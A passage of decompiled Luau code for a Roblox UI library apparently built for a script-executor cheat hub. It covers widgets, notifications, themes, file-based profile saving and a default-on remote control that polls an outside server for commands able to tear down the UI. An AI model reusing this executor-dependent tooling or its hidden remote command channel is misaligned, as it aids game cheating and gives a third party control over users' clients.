								v47(v753, 0.4, {
									Transparency = 0
								})
								task.wait(0.4)

								if TextButton6.Text ~= "..." then
									break
								end

								v47(v753, 0.4, {
									Transparency = 0.55
								})
								task.wait(0.4)
							end
						end)
					else
						v47(v753, 0.2, {
							Transparency = t3.bAccent
						})
					end
				end, function()
					if v748.Callback then
						pcall(v748.Callback)
					end
				end)
				v547(v750, (v748.Title or p156) .. " " .. (v748.Description or ""))

				local t42 = {
					Get = function()
						return Default
					end,
					Set = function(p161)
						Default = p161
						TextButton6.Text = v60(Default)
					end
				}

				if p156 then
					obj.Options[p156] = t42
				end

				return t42
			end
			t28.AddInput = function(p162, p163, p164)
				local v755 = p164 or {}
				local v756, v757 = v548(v755, 150)
				local Frame28 = v35("Frame", {
					Size = UDim2.fromOffset(140, 32),
					Position = UDim2.new(1, -153, 0, (v757 - 32) / 2),
					BackgroundColor3 = t3.inputBg,
					BorderSizePixel = 0,
					ZIndex = 2
				}, v756)

				v40(Frame28, 8)
				v110(Frame28, "BackgroundColor3", "inputBg")

				local v759 = v41(Frame28, t3.line, 1, 1)

				v110(v759, "Color", "line")

				local TextBox2 = v35("TextBox", {
					Size = UDim2.new(1, -20, 1, 0),
					Position = UDim2.fromOffset(10, 0),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansMedium,
					TextSize = 13,
					TextColor3 = t3.txt,
					PlaceholderText = v755.Placeholder or "",
					PlaceholderColor3 = t3.dim,
					Text = v755.Default ~= nil and tostring(v755.Default) or "",
					ClearTextOnFocus = false,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextTruncate = Enum.TextTruncate.AtEnd,
					ZIndex = 3
				}, Frame28)

				v110(TextBox2, "TextColor3", "txt")
				v110(TextBox2, "PlaceholderColor3", "dim")
				table.insert(t8, TextBox2.Focused:Connect(function()
					v47(v759, 0.15, {
						Color = t3.accent,
						Transparency = 0.2,
						Thickness = 1.5
					})
					v47(Frame28, 0.15, {
						Size = UDim2.fromOffset(146, 34)
					})
				end))
				table.insert(t8, TextBox2.FocusLost:Connect(function(enterPressed)
					v47(v759, 0.2, {
						Color = t3.line,
						Transparency = 1,
						Thickness = 1
					})
					v47(Frame28, 0.2, {
						Size = UDim2.fromOffset(140, 32)
					})

					local Text = TextBox2.Text

					if v755.Numeric then
						local v762 = tonumber(Text)

						if not v762 then
							TextBox2.Text = ""

							return
						end

						Text = v762
					end

					if v755.Callback then
						pcall(v755.Callback, Text, enterPressed)
					end
				end))
				v547(v756, (v755.Title or p163) .. " " .. (v755.Description or ""))

				local t43 = {
					Get = function()
						return v755.Numeric and tonumber(TextBox2.Text) or TextBox2.Text
					end,
					Set = function(p165)
						TextBox2.Text = tostring(p165)
					end
				}

				if p163 then
					obj.Options[p163] = t43
				end

				return t43
			end
			t28.AddParagraph = function(p166, p167)
				local v764 = p167 or {}
				local Frame28 = v35("Frame", {
					Size = UDim2.new(1, 0, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					BackgroundColor3 = t3.para,
					BackgroundTransparency = 0.08,
					BorderSizePixel = 0
				}, ScrollingFrame2)

				v40(Frame28, 11)
				v110(Frame28, "BackgroundColor3", "para")
				v110(v41(Frame28, t3.line, t3.bDiv, 1), "Color", "line")
				v42(Frame28, 12, 12, 13, 13)
				v35("UIListLayout", {
					Padding = UDim.new(0, 4),
					SortOrder = Enum.SortOrder.LayoutOrder
				}, Frame28)

				if v764.Title then
					v110(v35("TextLabel", {
						Size = UDim2.new(1, 0, 0, 17),
						BackgroundTransparency = 1,
						Font = Enum.Font.BuilderSansBold,
						TextSize = 13,
						TextColor3 = t3.txt,
						TextXAlignment = Enum.TextXAlignment.Left,
						Text = v764.Title
					}, Frame28), "TextColor3", "txt")
				end

				v110(v35("TextLabel", {
					Size = UDim2.new(1, 0, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansMedium,
					TextSize = 12,
					TextColor3 = t3.dim,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextWrapped = true,
					LineHeight = 1.25,
					RichText = true,
					Text = v764.Content or ""
				}, Frame28), "TextColor3", "dim")
				v547(Frame28, (v764.Title or "") .. " " .. (v764.Content or ""))

				return Frame28
			end
			t28.AddLabel = function(p168, p169)
				local Frame28 = v35("Frame", {
					Size = UDim2.new(1, 0, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					BackgroundTransparency = 1
				}, ScrollingFrame2)
				local TextLabel7 = v35("TextLabel", {
					Size = UDim2.new(1, -4, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					Position = UDim2.fromOffset(2, 0),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansMedium,
					TextSize = 12,
					TextColor3 = t3.dim,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextWrapped = true,
					RichText = true,
					Text = p169 or ""
				}, Frame28)

				v110(TextLabel7, "TextColor3", "dim")
				v547(Frame28, p169 or "")

				return {
					Set = function(p170)
						TextLabel7.Text = tostring(p170)
					end,
					Get = function()
						return TextLabel7.Text
					end
				}
			end
			t28.AddDivider = function()
				local Frame28 = v35("Frame", {
					Size = UDim2.new(1, 0, 0, 9),
					BackgroundTransparency = 1
				}, ScrollingFrame2)

				v35("Frame", {
					Size = UDim2.new(1, -4, 0, 1),
					Position = UDim2.new(0, 2, 0.5, 0),
					BackgroundColor3 = Color3.new(1, 1, 1),
					BackgroundTransparency = t3.bDiv,
					BorderSizePixel = 0
				}, Frame28)
				v547(Frame28, "")

				return Frame28
			end
			t28.AddInfoPanel = function(p171, p172, p173)
				local v769 = p173 or {}
				local Frame28 = v35("Frame", {
					Size = UDim2.new(1, 0, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					BackgroundColor3 = t3.row,
					BackgroundTransparency = t3.cardTr,
					BorderSizePixel = 0
				}, ScrollingFrame2)

				v40(Frame28, 11)
				v110(Frame28, "BackgroundColor3", "row")
				v42(Frame28, 12, 12, 14, 14)
				v35("UIListLayout", {
					Padding = UDim.new(0, 6),
					SortOrder = Enum.SortOrder.LayoutOrder
				}, Frame28)

				local Frame29 = v35("Frame", {
					Size = UDim2.new(1, 0, 0, 24),
					BackgroundTransparency = 1,
					LayoutOrder = 1
				}, Frame28)
				local n24 = 0
				local Icon2 = v769.Icon and v29(v769.Icon) or nil

				if Icon2 then
					local ImageLabel = v35("ImageLabel", {
						Size = UDim2.fromOffset(16, 16),
						Position = UDim2.fromOffset(0, 4),
						BackgroundTransparency = 1,
						Image = Icon2,
						ImageColor3 = t3.accent
					}, Frame29)

					v109(function()
						ImageLabel.ImageColor3 = t3.accent
					end)
					n24 = 24
				end

				v110(v35("TextLabel", {
					Size = UDim2.new(1, -n24 - 90, 1, 0),
					Position = UDim2.fromOffset(n24, 0),
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansBold,
					TextSize = 14,
					TextColor3 = t3.txt,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextTruncate = Enum.TextTruncate.AtEnd,
					Text = v769.Title or "Info"
				}, Frame29), "TextColor3", "txt")

				local Frame30 = v35("Frame", {
					Size = UDim2.fromOffset(0, 22),
					AutomaticSize = Enum.AutomaticSize.X,
					AnchorPoint = Vector2.new(1, 0.5),
					Position = UDim2.new(1, 0, 0.5, 0),
					BackgroundColor3 = t3.hole,
					BackgroundTransparency = 0.28,
					BorderSizePixel = 0,
					Visible = (v769.Status or "") ~= ""
				}, Frame29)

				v40(Frame30, 8)

				local v776 = v41(Frame30, t3.line, 0.86, 1)

				v35("UIListLayout", {
					FillDirection = Enum.FillDirection.Horizontal,
					Padding = UDim.new(0, 8),
					VerticalAlignment = Enum.VerticalAlignment.Center
				}, Frame30)
				v35("UIPadding", {
					PaddingLeft = UDim.new(0, 9),
					PaddingRight = UDim.new(0, 11)
				}, Frame30)

				local Frame31 = v35("Frame", {
					Size = UDim2.fromOffset(3, 12),
					BackgroundColor3 = t3.accent,
					BorderSizePixel = 0,
					LayoutOrder = 1
				}, Frame30)

				v40(Frame31, 2)

				local v778 = Frame31
				local v779 = v35
				local s9 = "TextLabel"
				local v781 = v779(s9, {
					Size = UDim2.fromOffset(0, 22),
					AutomaticSize = Enum.AutomaticSize.X,
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansBold,
					TextSize = 11,
					TextColor3 = t3.txt,
					Text = v73(v769.Status or ""),
					LayoutOrder = 2
				}, Frame30)
				local u782 = false

				v109(function()
					if not u782 then
						Frame31.BackgroundColor3 = t3.accent
					end

					v776.Color = t3.line
					v781.TextColor3 = t3.txt
					Frame30.BackgroundColor3 = t3.hole
				end)

				local Frame32 = v35("Frame", {
					Size = UDim2.new(1, 0, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					BackgroundTransparency = 1,
					LayoutOrder = 3
				}, Frame28)

				v35("UIGridLayout", {
					CellSize = UDim2.new(0.5, -5, 0, 50),
					CellPadding = UDim2.fromOffset(10, 8),
					SortOrder = Enum.SortOrder.LayoutOrder
				}, Frame32)

				local t44 = {}
				local n25 = 10

				local function v786(p174, p175)
					local Frame33 = v35("Frame", {
						BackgroundColor3 = t3.hole,
						BackgroundTransparency = 0.35,
						BorderSizePixel = 0,
						LayoutOrder = n25
					}, Frame32)

					n25 += 1
					v40(Frame33, 9)
					v110(Frame33, "BackgroundColor3", "hole")

					local Frame34 = v35("Frame", {
						Size = UDim2.fromOffset(3, 0),
						Position = UDim2.new(0, 0, 0.5, 0),
						AnchorPoint = Vector2.new(0, 0.5),
						BackgroundColor3 = t3.accent,
						BorderSizePixel = 0
					}, Frame33)

					Frame33:GetPropertyChangedSignal("AbsoluteSize"):Connect(function()
						Frame34.Size = UDim2.fromOffset(3, math.max(Frame33.AbsoluteSize.Y - 16, 8))
					end)
					Frame34.Size = UDim2.fromOffset(3, 34)
					v40(Frame34, 2)
					v109(function()
						Frame34.BackgroundColor3 = t3.accent
					end)
					v110(v35("TextLabel", {
						Size = UDim2.new(1, -24, 0, 14),
						Position = UDim2.fromOffset(14, 9),
						BackgroundTransparency = 1,
						Font = Enum.Font.BuilderSansBold,
						TextSize = 11,
						TextColor3 = t3.dim,
						TextXAlignment = Enum.TextXAlignment.Left,
						TextTruncate = Enum.TextTruncate.AtEnd,
						Text = string.upper(tostring(p174))
					}, Frame33), "TextColor3", "dim")

					local TextLabel7 = v35("TextLabel", {
						Size = UDim2.new(1, -24, 0, 20),
						Position = UDim2.fromOffset(14, 24),
						BackgroundTransparency = 1,
						Font = Enum.Font.BuilderSansExtraBold,
						TextSize = 17,
						TextColor3 = t3.txt,
						TextXAlignment = Enum.TextXAlignment.Left,
						TextTruncate = Enum.TextTruncate.AtEnd,
						RichText = true,
						Text = p175 ~= nil and tostring(p175) or "—"
					}, Frame33)

					v110(TextLabel7, "TextColor3", "txt")
					t44[p174] = TextLabel7

					return TextLabel7
				end

				local Fields = v769.Fields or {}

				for _, Field in ipairs(Fields) do
					v786(Field.Key or Field[1] or "?", Field.Value or Field[2])
				end

				v547(Frame28, (v769.Title or "") .. " " .. (v769.Status or ""))

				local t45 = {
					SetField = function(p176, p177)
						local v794 = t44[p176] or v786(p176, p177)
						local text = p177 ~= nil and tostring(p177) or "—"

						if v794.Text ~= text then
							v794.Text = text
							v794.TextColor3 = t3.accent
							v47(v794, 0.6, {
								TextColor3 = t3.txt
							})
						end
					end,
					SetStatus = function(p178, p179)
						v781.Text = v73(tostring(p178 or ""))
						Frame30.Visible = v781.Text ~= ""

						if typeof(p179) == "Color3" then
							u782 = true
							v778.BackgroundColor3 = p179
							v776.Color = p179:Lerp(Color3.new(0, 0, 0), 0.2)
							v781.TextColor3 = p179:Lerp(Color3.new(1, 1, 1), 0.35)
						else
							u782 = false
							v778.BackgroundColor3 = t3.accent
							v776.Color = t3.line
							v781.TextColor3 = t3.txt
						end
					end,
					GetField = function(p180)
						return t44[p180] and t44[p180].Text or nil
					end
				}

				if p172 then
					obj.Options[p172] = t45
				end

				return t45
			end

			return t28
		end
	end

	do
		local Frame23 = v35("Frame", {
			Size = UDim2.fromOffset(300, 520),
			Position = UDim2.new(1, -324, 1, -544),
			BackgroundTransparency = 1
		}, ScreenGui)

		v35("UIListLayout", {
			Padding = UDim.new(0, 10),
			VerticalAlignment = Enum.VerticalAlignment.Bottom,
			SortOrder = Enum.SortOrder.LayoutOrder
		}, Frame23)

		local t46 = {
			info = {
				c = function()
					return t3.accent
				end
			},
			success = {
				c = function()
					return Color3.fromRGB(80, 220, 130)
				end
			},
			error = {
				c = function()
					return Color3.fromRGB(255, 80, 96)
				end
			},
			warning = {
				c = function()
					return Color3.fromRGB(255, 190, 60)
				end
			}
		}

		local function v798(p181, p182, p183)
			local Frame24 = v35("Frame", {
				Size = UDim2.fromOffset(18, 18),
				BackgroundTransparency = 1,
				ZIndex = 4
			}, p181)

			if p182 == "success" then
				v35("Frame", {
					Size = UDim2.fromOffset(5, 2),
					Position = UDim2.fromOffset(3, 10),
					Rotation = 45,
					BackgroundColor3 = p183,
					BorderSizePixel = 0,
					ZIndex = 4
				}, Frame24)
				v35("Frame", {
					Size = UDim2.fromOffset(9, 2),
					Position = UDim2.fromOffset(6, 9),
					Rotation = -50,
					BackgroundColor3 = p183,
					BorderSizePixel = 0,
					ZIndex = 4
				}, Frame24)
			elseif p182 == "error" then
				v35("Frame", {
					Size = UDim2.fromOffset(12, 2),
					Position = UDim2.new(0.5, 0, 0.5, 0),
					Rotation = 45,
					AnchorPoint = Vector2.new(0.5, 0.5),
					BackgroundColor3 = p183,
					BorderSizePixel = 0,
					ZIndex = 4
				}, Frame24)
				v35("Frame", {
					Size = UDim2.fromOffset(12, 2),
					Position = UDim2.new(0.5, 0, 0.5, 0),
					Rotation = -45,
					AnchorPoint = Vector2.new(0.5, 0.5),
					BackgroundColor3 = p183,
					BorderSizePixel = 0,
					ZIndex = 4
				}, Frame24)
			else
				v35("Frame", {
					Size = UDim2.fromOffset(2, 7),
					Position = UDim2.fromOffset(8, 3),
					BackgroundColor3 = p183,
					BorderSizePixel = 0,
					ZIndex = 4
				}, Frame24)
				v35("Frame", {
					Size = UDim2.fromOffset(2, 2),
					Position = UDim2.fromOffset(8, 12),
					BackgroundColor3 = p183,
					BorderSizePixel = 0,
					ZIndex = 4
				}, Frame24)
			end

			return Frame24
		end

		obj.Notify = function(p184, p185)
			local v800 = p185 or {}
			local Duration = v800.Duration or 4
			local Type = v800.Type or v800.Kind or "info"
			local v803 = (t46[Type] or t46.info).c()
			local Frame24 = v35("Frame", {
				Size = UDim2.new(1, 0, 0, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				BackgroundTransparency = 1
			}, Frame23)

			v35("ImageLabel", {
				Image = "rbxassetid://6015897843",
				ScaleType = Enum.ScaleType.Slice,
				SliceCenter = Rect.new(49, 49, 450, 450),
				ImageColor3 = Color3.new(0, 0, 0),
				ImageTransparency = 0.55,
				BackgroundTransparency = 1,
				Size = UDim2.new(1, 36, 1, 36),
				AnchorPoint = Vector2.new(0.5, 0.5),
				Position = UDim2.new(0.5, 0, 0.5, 5),
				ZIndex = 1
			}, Frame24)

			local TextButton4 = v35("TextButton", {
				Size = UDim2.new(1, 0, 0, 0),
				Position = UDim2.fromOffset(340, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				BackgroundColor3 = t3.panel2,
				BackgroundTransparency = 0.04,
				AutoButtonColor = false,
				Text = "",
				BorderSizePixel = 0,
				ClipsDescendants = true,
				ZIndex = 2
			}, Frame24)

			v40(TextButton4, 12)

			local v806 = v41(TextButton4, v803, 0.55, 1)

			v40(v35("Frame", {
				Size = UDim2.new(0, 3, 1, -16),
				Position = UDim2.fromOffset(0, 8),
				BackgroundColor3 = v803,
				BorderSizePixel = 0,
				ZIndex = 4
			}, TextButton4), 2)

			local Frame25 = v35("Frame", {
				Size = UDim2.fromOffset(28, 28),
				Position = UDim2.fromOffset(13, 12),
				BackgroundColor3 = v803,
				BackgroundTransparency = v800.Image and 1 or 0.82,
				BorderSizePixel = 0,
				ClipsDescendants = true,
				ZIndex = 3
			}, TextButton4)

			v40(Frame25, v800.Image and 8 or 14)

			if v800.Image then
				local v808 = tostring(v800.Image)

				if not string.find(v808, "rbxasset", 1, true) and tonumber(v808) then
					v808 = "rbxassetid://" .. v808
				end

				v35("ImageLabel", {
					Size = UDim2.new(1, 0, 1, 0),
					BackgroundTransparency = 1,
					Image = v808,
					ScaleType = Enum.ScaleType.Crop,
					ZIndex = 4
				}, Frame25)
			else
				v798(Frame25, Type, v803).Position = UDim2.fromOffset(5, 5)
			end

			local Frame26 = v35("Frame", {
				Size = UDim2.new(1, -52, 0, 0),
				Position = UDim2.fromOffset(50, 0),
				AutomaticSize = Enum.AutomaticSize.Y,
				BackgroundTransparency = 1,
				ZIndex = 3
			}, TextButton4)

			v42(Frame26, 12, 14, 0, 14)
			v35("UIListLayout", {
				Padding = UDim.new(0, 3),
				SortOrder = Enum.SortOrder.LayoutOrder
			}, Frame26)

			local TextLabel6 = v35("TextLabel", {
				Size = UDim2.new(1, 0, 0, 18),
				BackgroundTransparency = 1,
				Font = Enum.Font.BuilderSansBold,
				TextSize = 14,
				TextColor3 = t3.txt,
				RichText = true,
				TextXAlignment = Enum.TextXAlignment.Left,
				Text = v800.Title or v98.Title or "TSUO",
				ZIndex = 3
			}, Frame26)
			local TextLabel7

			if v800.Content and v800.Content ~= "" then
				TextLabel7 = v35("TextLabel", {
					Size = UDim2.new(1, 0, 0, 0),
					AutomaticSize = Enum.AutomaticSize.Y,
					BackgroundTransparency = 1,
					Font = Enum.Font.BuilderSansMedium,
					TextSize = 12,
					TextColor3 = t3.dim,
					RichText = true,
					TextXAlignment = Enum.TextXAlignment.Left,
					TextWrapped = true,
					Text = v800.Content,
					ZIndex = 3
				}, Frame26)
			end

			local Frame27 = v35("Frame", {
				Size = UDim2.new(1, -16, 0, 2),
				Position = UDim2.new(0, 8, 1, -4),
				AnchorPoint = Vector2.new(0, 1),
				BackgroundColor3 = v803,
				BackgroundTransparency = 0.8,
				BorderSizePixel = 0,
				ZIndex = 3
			}, TextButton4)

			v40(Frame27, 2)

			local Frame28 = v35("Frame", {
				Size = UDim2.new(1, 0, 1, 0),
				BackgroundColor3 = v803,
				BorderSizePixel = 0,
				ZIndex = 4
			}, Frame27)

			v35("UICorner", {
				CornerRadius = UDim.new(1, 0)
			}, Frame28)

			local u814 = false
			local u815 = Duration
			local u816 = false

			local function v817()
				if u814 then
					return
				end

				u814 = true
				v47(TextButton4, 0.28, {
					Position = UDim2.fromOffset(340, 0)
				}, Enum.EasingStyle.Quart, Enum.EasingDirection.In)
				v47(v806, 0.25, {
					Transparency = 1
				})
				task.delay(0.3, function()
					pcall(function()
						Frame24:Destroy()
					end)
				end)
			end

			v47(TextButton4, 0.45, {
				Position = UDim2.fromOffset(0, 0)
			}, Enum.EasingStyle.Back)
			TextButton4.MouseEnter:Connect(function()
				u816 = true
			end)
			TextButton4.MouseLeave:Connect(function()
				u816 = false
			end)
			TextButton4.MouseButton1Click:Connect(function()
				if v800.OnClick then
					pcall(v800.OnClick)
				end

				v817()
			end)
			task.spawn(function()
				while not u814 and u815 > 0 do
					local v818 = task.wait()

					if not u816 then
						u815 -= v818
					end

					if not u814 then
						Frame28.Size = UDim2.new(math.clamp(u815 / Duration, 0, 1), 0, 1, 0)
					end
				end

				if not u814 then
					v817()
				end
			end)

			return {
				SetTitle = function(p186)
					TextLabel6.Text = tostring(p186)
				end,
				SetContent = function(p187)
					if TextLabel7 then
						TextLabel7.Text = tostring(p187)
					end
				end,
				Close = v817
			}
		end
	end

	obj.GetConfig = function()
		local t47 = {}

		for k, option in pairs(obj.Options) do
			if option.Get then
				local ok, result = pcall(option.Get)

				if ok then
					if typeof(result) == "Color3" then
						result = {
							__color = true,
							r = math.floor(result.R * 255 + 0.5),
							g = math.floor(result.G * 255 + 0.5),
							b = math.floor(result.B * 255 + 0.5)
						}
					elseif typeof(result) == "EnumItem" then
						result = {
							__enum = true,
							t = tostring(result.EnumType),
							n = result.Name
						}
					end

					t47[k] = result
				end
			end
		end

		return t47
	end
	obj.SetConfig = function(p188, p189, p190)
		local v824 = p189 or {}

		for k, v in pairs(v824) do
			local v827 = obj.Options[k]

			if v827 and v827.Set then
				if not p190 and v827.Get then
					local ok, result = pcall(v827.Get)

					if ok and result ~= nil then
						if type(result) == "number" and type(v) == "number" and result == v then
							pcall(v827.Set, v + 1, true)

							local ok2, result2 = pcall(v827.Get)

							if ok2 and result2 == v then
								pcall(v827.Set, v - 1, true)
							end
						elseif type(result) == "boolean" and type(v) == "boolean" and result == v then
							pcall(v827.Set, not v, true)
						end
					end
				end

				if type(v) == "table" and v.__color then
					v = Color3.fromRGB(v.r or v[1] or 255, v.g or v[2] or 255, v.b or v[3] or 255)
				elseif type(v) == "table" and v.__enum then
					local ok, result = pcall(function()
						return Enum[v.t][v.n]
					end)

					v = ok and result or nil
				elseif type(v) == "table" and v.__key then
					local ok, result = pcall(function()
						return Enum.KeyCode[v.n or v[1]]
					end)

					v = ok and result or nil
				end

				pcall(v827.Set, v, p190 == true)
			end
		end
	end

	do
		local HttpService = v4("HttpService")
		local v837 = type(writefile) == "function" and type(readfile) == "function" and type(isfile) == "function"
		local AutoSave = v98.AutoSave
		local t48 = {}
		local s10 = "Padrao"

		local function v841()
			return AutoSave .. "_meta.json"
		end
		local function v842(p191)
			return AutoSave .. "_" .. p191 .. ".json"
		end
		local function v843(p192)
			if not v837 or not isfile(p192) then
				return nil
			end

			local ok, result = pcall(function()
				return HttpService:JSONDecode(readfile(p192))
			end)
			local v846 = ok and result or nil

			return v846
		end
		local function v847(p193, p194)
			if not v837 then
				return false
			end

			local function v848()
				writefile(p193, HttpService:JSONEncode(p194))
			end

			return pcall(v848)
		end
		local function v849()
			if not AutoSave then
				return
			end

			local t49 = {
				profiles = t48,
				active = s10
			}

			v847(v841(), t49)
		end

		obj.SaveProfile = function(p195, p196)
			local v851 = p196 or s10

			if not AutoSave then
				return false
			end

			local v852 = false

			for _, v in ipairs(t48) do
				if v == v851 then
					v852 = true

					break
				end
			end

			if not v852 then
				table.insert(t48, v851)
			end

			s10 = v851

			local v855 = v847(v842(v851), obj:GetConfig())

			v849()

			return v855
		end
		obj.LoadProfile = function(p197, p198, p199)
			if not AutoSave then
				return false
			end

			local v856 = v843(v842(p198))

			if not v856 then
				return false
			end

			s10 = p198
			obj:SetConfig(v856, p199)
			v849()

			return true
		end
		obj.DeleteProfile = function(p200, p201)
			if not AutoSave then
				return false
			end

			for i, v in ipairs(t48) do
				if v == p201 then
					table.remove(t48, i)

					break
				end
			end

			pcall(function()
				if type(delfile) == "function" and isfile(v842(p201)) then
					delfile(v842(p201))
				end
			end)

			if s10 == p201 then
				s10 = t48[1] or "Padrao"
			end

			v849()

			return true
		end
		obj.ListProfiles = function()
			return t48
		end
		obj.GetActiveProfile = function()
			return s10
		end

		if AutoSave then
			local v859 = v843(v841())

			if v859 and type(v859.profiles) == "table" then
				t48 = v859.profiles
				s10 = v859.active or t48[1] or "Padrao"
			end

			if #t48 == 0 then
				t48 = { "Padrao" }
			end

			task.defer(function()
				obj:LoadProfile(s10, false)
			end)
			task.spawn(function()
				local v860

				while ScreenGui.Parent do
					task.wait(1.5)

					local ok, result = pcall(function()
						return HttpService:JSONEncode(obj:GetConfig())
					end)

					if ok and result ~= v860 then
						if v860 ~= nil then
							pcall(function()
								writefile(v842(s10), result)
							end)
						end

						v860 = result
					end
				end
			end)
		end

		obj.AddProfileManager = function(p202, p203, p204)
			local v863 = p204
			local v864 = v863 or {}

			p203:AddSection(v864.Section or "PROFILES")

			local v865 = p203
			local AddDropdown = p203.AddDropdown
			local s11 = "__profile"
			local t50 = {
				Title = "Active profile",
				Description = AutoSave and "Auto-saves changes" or "No filesystem",
				Icon = "key"
			}

			t50.Values = obj:ListProfiles()
			t50.Default = obj:GetActiveProfile()
			t50.Callback = function(p205)
				obj:LoadProfile(p205)
			end

			local v869 = AddDropdown(v865, s11, t50)

			p203:AddInput("__profile_new", {
				Title = "New profile",
				Description = "Type a name and press Enter",
				Placeholder = "nome do perfil...",
				Callback = function(p206, p207)
					if p207 and p206 ~= "" then
						obj:SaveProfile(p206)
						v869.SetValues(obj:ListProfiles())
						v869.Set(p206, true)
						obj:Notify({
							Title = "Profile",
							Type = "success",
							Content = "Created and active: " .. p206,
							Duration = 3
						})
					end
				end
			})
			p203:AddButton({
				Title = "Save now",
				Description = "Saves the current state to the active profile",
				Icon = "key",
				ButtonText = "Save",
				Callback = function()
					local v870 = obj:SaveProfile()

					obj:Notify({
						Title = "Profile",
						Type = v870 and "success" or "error",
						Content = v870 and "Saved: " .. obj:GetActiveProfile() or "No filesystem.",
						Duration = 3
					})
				end
			})
			p203:AddButton({
				Title = "Delete active profile",
				Description = "Removes the profile file",
				ButtonText = "Delete",
				Variant = "ghost",
				Callback = function()
					local activeProfile = obj:GetActiveProfile()

					obj:DeleteProfile(activeProfile)
					v869.SetValues(obj:ListProfiles())
					v869.Set(obj:GetActiveProfile(), true)
					obj:Notify({
						Title = "Profile",
						Type = "warning",
						Content = "Deleted: " .. activeProfile,
						Duration = 3
					})
				end
			})
		end
	end

	do
		obj.SetAccent = function(p208, p209)
			if typeof(p209) ~= "Color3" then
				return
			end

			t3.accent = p209
			t3.accent2 = p209:Lerp(Color3.new(0, 0, 0), 0.28)

			for _, v in ipairs(t9) do
				pcall(v)
			end
		end
	end

	obj.AddConsole = function()
		local function v874()
		end

		return {
			Get = function()
				return {}
			end,
			Clear = v874,
			SetWebhook = v874,
			Report = v874
		}
	end
	obj.SetTheme = function(p210, p211)
		local v875 = t2[p211]

		if not v875 then
			return
		end

		for k, v in pairs(v875) do
			t3[k] = v
		end

		for _, v in ipairs(t9) do
			pcall(v)
		end
	end
	obj.GetThemes = function()
		local t51 = {}

		for k in pairs(t2) do
			table.insert(t51, k)
		end

		table.sort(t51, function(a, b)
			if a == "Lepo" then return true end
			if b == "Lepo" then return false end
			return a < b
		end)

		return t51
	end
	obj.Minimize = function(p212, p213)
		if p213 == nil then
			p213 = not u404
		end

		v405(p213)
	end
	obj.Toggle = obj.Minimize
	obj.SetKeyExpiry = function(p214, p215)
		if p215 == nil then
			u171 = nil

			return
		end

		local v882 = tonumber(p215)

		if not v882 then
			u171 = nil

			return
		end

		if v882 > 1e11 then
			v882 /= 1000
		end

		u171 = math.floor(v882)
	end

	do
		obj.Destroy = function()
			for _, v in ipairs(t8) do
				pcall(function()
					v:Disconnect()
				end)
			end

			pcall(function()
				ScreenGui:Destroy()
			end)

			if t7._activeSG == ScreenGui then
				t7._activeSG = nil
			end
		end
	end

	do
		local Remote = v98.Remote

		if Remote ~= false then
			if type(Remote) ~= "table" then
				Remote = {}
			end

			local url = Remote.url or "https://tsuoblox.com/api/ui/control"
			local v887 = tostring(Remote.version or "4.3")
			local v888 = tostring(Remote.hub or "")
			local v889 = tonumber(Remote.pollSeconds) or 180
			local HttpService = v4("HttpService")
			local v891 = url

			if v888 ~= "" then
				local ok, result = pcall(function()
					return HttpService:UrlEncode(v888)
				end)

				v891 = url .. (url:find("?") and "&" or "?") .. "hub=" .. (ok and result or v888)
			end

			local cmdId
			local u895 = false
			local u896
			local u897 = false

			local function v898(p216)
				local v899 = tonumber(p216.cmdAt) or 0

				if v899 <= 0 then
					return false
				end

				local v900 = os.time() - v899 / 1000

				return v900 < 900 and v900 > -120
			end
			local function v901(p217)
				local cmdTarget = p217.cmdTarget

				if type(cmdTarget) ~= "table" or #cmdTarget == 0 then
					return true
				end

				for _, v in ipairs(cmdTarget) do
					if tostring(v) == "all" then
						return true
					end

					if v888 == "" or tostring(v) ~= v888 then
						continue
					end

					return true
				end

				return false
			end
			local function v905(p218, p219)
				if p219 == "" then
					return false
				end

				local v906 = p218:gmatch("%d+")
				local v907 = p219:gmatch("%d+")

				while true do
					local v908 = v906()
					local v909 = v907()

					if v908 or v909 then
						local v910 = tonumber(v908) or 0
						local v911 = tonumber(v909) or 0

						if v910 < v911 then
							return true
						end

						if v911 < v910 then
							return false
						end

						continue
					end

					break
				end

				return false
			end
			local function v912(p220)
				if u895 then
					return
				end

				u895 = true
				pcall(function()
					obj:Destroy()
				end)
				pcall(function()
					local ScreenGui2 = v35("ScreenGui", {
						Name = v23(),
						ResetOnSpawn = false,
						IgnoreGuiInset = true,
						DisplayOrder = 999999
					})
					local v914, s12, t52

					if type(gethui) == "function" then
						pcall(function()
							ScreenGui2.Parent = gethui()
						end)

						if ScreenGui2.Parent then
							v914 = v35
							s12 = "Frame"
							t52 = {
								Size = UDim2.fromOffset(360, 0),
								AutomaticSize = Enum.AutomaticSize.Y,
								AnchorPoint = Vector2.new(0.5, 0),
								Position = UDim2.new(0.5, 0, 0, 16),
								BackgroundColor3 = t3.panel
							}
						else
							pcall(function()
								ScreenGui2.Parent = v4("CoreGui")
							end)
							v914 = v35
							s12 = "Frame"
							t52 = {
								Size = UDim2.fromOffset(360, 0),
								AutomaticSize = Enum.AutomaticSize.Y,
								AnchorPoint = Vector2.new(0.5, 0),
								Position = UDim2.new(0.5, 0, 0, 16),
								BackgroundColor3 = t3.panel
							}
						end
					else
						if ScreenGui2.Parent then
							v914 = v35
							s12 = "Frame"
							t52 = {
								Size = UDim2.fromOffset(360, 0),
								AutomaticSize = Enum.AutomaticSize.Y,
								AnchorPoint = Vector2.new(0.5, 0),
								Position = UDim2.new(0.5, 0, 0, 16),
								BackgroundColor3 = t3.panel
							}
						else
							pcall(function()
								ScreenGui2.Parent = v4("CoreGui")
							end)
							v914 = v35
							s12 = "Frame"
							t52 = {
								Size = UDim2.fromOffset(360, 0),
